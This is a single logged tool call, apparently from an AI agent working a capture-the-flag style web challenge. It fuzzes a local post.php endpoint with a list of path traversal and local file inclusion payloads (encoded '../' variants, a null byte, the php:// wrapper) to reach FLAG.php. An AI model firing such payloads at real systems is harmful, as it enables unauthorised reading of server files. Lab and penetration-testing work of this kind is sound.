# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":512,"max-requests":12,"url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["ScriptKiddie.php","nonexist.php","ScriptKiddie.php%00","../","php://","..","..%2f","..%252f","%2e%2e/","....//","....\\\\//","..;/","ScriptKiddie.php/../../FLAG.php","ScriptKiddie.php/../../../../../../FLAG.php","..\\\\..\\\\FLAG.php"]}},"identifier":"lfi_filter_fingerprint"}
```

